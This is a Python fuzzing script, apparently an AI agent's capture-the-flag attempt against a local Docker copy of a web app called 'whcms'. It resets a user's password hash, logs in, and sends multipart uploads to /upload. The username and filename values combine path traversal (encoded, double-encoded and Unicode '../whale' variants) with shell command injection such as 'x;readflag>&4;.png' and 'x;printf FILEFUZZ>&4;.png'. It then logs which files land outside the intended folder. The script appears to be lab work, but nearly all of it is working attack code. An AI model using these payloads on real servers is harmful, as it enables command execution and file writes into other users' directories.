#!/usr/bin/env python3
import http.client
import json
import os
from pathlib import Path
import shutil
import sqlite3
import subprocess
import time
from urllib.parse import urlencode


ATT = Path(__file__).resolve().parent
CHAL = ATT.parents[1]
OUT = ATT / "upload_multipart_path_fuzz"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex05-upload-fuzz"
WEB_PORT = 18096
KNOWN_READER_HASH = "c060a96bb165008e8cc72c309ab4359e3f3e2951d460250fe1c4e34c74bf998f"


PNG = bytes.fromhex(
    "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
    "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
)


def reset_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    src = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(src / rel, RUNTIME / rel)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    db.execute("update users set password_hash=? where username='reader'", (KNOWN_READER_HASH,))
    db.commit()
    db.close()
    for p in OUT.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def start_web():
    subprocess.run(["docker", "rm", "-f", NAME], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    sh = "set -euo pipefail; chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms; gosu whcms /app/bin/whcms-web"
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "-p", f"127.0.0.1:{WEB_PORT}:3000",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "-e", "SIGNER_URL=http://127.0.0.1:9",
        "--entrypoint", "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    return subprocess.Popen(cmd, stdout=(OUT / "web.stdout").open("wb"), stderr=(OUT / "web.stderr").open("wb"))


def web_request(method, path, headers=None, body=None):
    conn = http.client.HTTPConnection("127.0.0.1", WEB_PORT, timeout=8)
    conn.request(method, path, body=body, headers=headers or {})
    resp = conn.getresponse()
    data = resp.read()
    out = {
        "status": resp.status,
        "headers": {k.lower(): v for k, v in resp.getheaders()},
        "body_head": data[:400].decode("utf-8", "replace"),
    }
    conn.close()
    return out


def wait_ready():
    for _ in range(80):
        try:
            if web_request("GET", "/")["status"] in (200, 302):
                return True
        except Exception:
            pass
        time.sleep(0.25)
    return False


def multipart(fields, files):
    boundary = "----codex05boundary"
    chunks = []
    for name, value in fields:
        chunks.append(f"--{boundary}\r\n".encode())
        chunks.append(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
        chunks.append(str(value).encode("utf-8", "surrogatepass") + b"\r\n")
    for field, filename, content, ctype in files:
        chunks.append(f"--{boundary}\r\n".encode())
        chunks.append(
            f'Content-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
            f"Content-Type: {ctype}\r\n\r\n"
        .encode("utf-8", "surrogatepass"))
        chunks.append(content + b"\r\n")
    chunks.append(f"--{boundary}--\r\n".encode())
    body = b"".join(chunks)
    return body, f"multipart/form-data; boundary={boundary}"


def tree():
    root = RUNTIME / "uploads"
    rows = []
    if not root.exists():
        return rows
    for p in sorted(root.rglob("*")):
        rel = str(p.relative_to(root))
        rows.append({"path": rel, "type": "dir" if p.is_dir() else "file", "size": p.stat().st_size if p.is_file() else None})
    return rows


def main():
    reset_runtime()
    proc = start_web()
    result = {"cases": []}
    try:
        if not wait_ready():
            raise RuntimeError("web not ready")
        login = web_request("GET", "/login?" + urlencode({"username": "reader", "password": "readerpw"}))
        cookie = login["headers"].get("set-cookie", "").split(";", 1)[0]
        result["login"] = login
        result["cookie"] = cookie
        cases = []
        folder_values = [
            "profile",
            "x;readflag>&4;.png",
            "../whale/x;readflag>&4;.png",
            "a/../../whale/x;readflag>&4;.png",
            "..%2fwhale%2fx;readflag>&4;.png",
            "..%252fwhale%252fx;readflag>&4;.png",
            "..\\whale\\x;readflag>&4;.png",
            "....//whale//x;readflag>&4;.png",
            ".%2e/%77hale/x;readflag>&4;.png",
            "%2e%2e%2fwhale%2fx;readflag>&4;.png",
            "\u2024\u2024/whale/x;readflag>&4;.png",
            "..\u2215whale\u2215x;readflag>&4;.png",
        ]
        filenames = [
            "tiny.png",
            "../whale/nameescape.png",
            "..%2fwhale%2fnameescape.png",
            "subdir/keep.png",
            "x;printf FILEFUZZ>&4;.png",
        ]
        fields = ["file", "image", "avatar", "upload", "media"]
        for folder in folder_values:
            cases.append((f"folder:{folder}", [("username", folder)], [("image", "tiny.png", PNG, "image/png")]))
        for field in fields:
            cases.append((f"filefield:{field}", [("username", "profile")], [(field, "tiny.png", PNG, "image/png")]))
        for filename in filenames:
            cases.append((f"filename:{filename}", [("username", "profile")], [("image", filename, PNG, "image/png")]))
        cases.append(("duplicate-username-last-whale", [("username", "profile"), ("username", "../whale/x;readflag>&4;.png")], [("image", "tiny.png", PNG, "image/png")]))
        cases.append(("duplicate-username-first-whale", [("username", "../whale/x;readflag>&4;.png"), ("username", "profile")], [("image", "tiny.png", PNG, "image/png")]))

        for label, fields_in, files_in in cases:
            before = tree()
            body, ctype = multipart(fields_in, files_in)
            resp = web_request("POST", "/upload", headers={"Cookie": cookie, "Content-Type": ctype, "Content-Length": str(len(body))}, body=body)
            after = tree()
            new = [x for x in after if x not in before]
            result["cases"].append({
                "label": label,
                "fields": fields_in,
                "files": [{"field": f[0], "filename": f[1], "ctype": f[3]} for f in files_in],
                "response": resp,
                "new_paths": new,
            })
    finally:
        subprocess.run(["docker", "rm", "-f", NAME], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if proc.poll() is None:
            proc.kill()
    result["final_tree"] = tree()
    result["whale_paths"] = [x for x in result["final_tree"] if x["path"].startswith("whale/")]
    result["reader_paths"] = [x for x in result["final_tree"] if x["path"].startswith("reader/")]
    (OUT / "result.json").write_text(json.dumps(result, indent=2) + "\n")
    summary = {
        "case_count": len(result["cases"]),
        "login_status": result.get("login", {}).get("status"),
        "accepted": [
            {"label": c["label"], "new_paths": c["new_paths"]}
            for c in result["cases"] if c["new_paths"]
        ],
        "whale_paths": result["whale_paths"],
    }
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
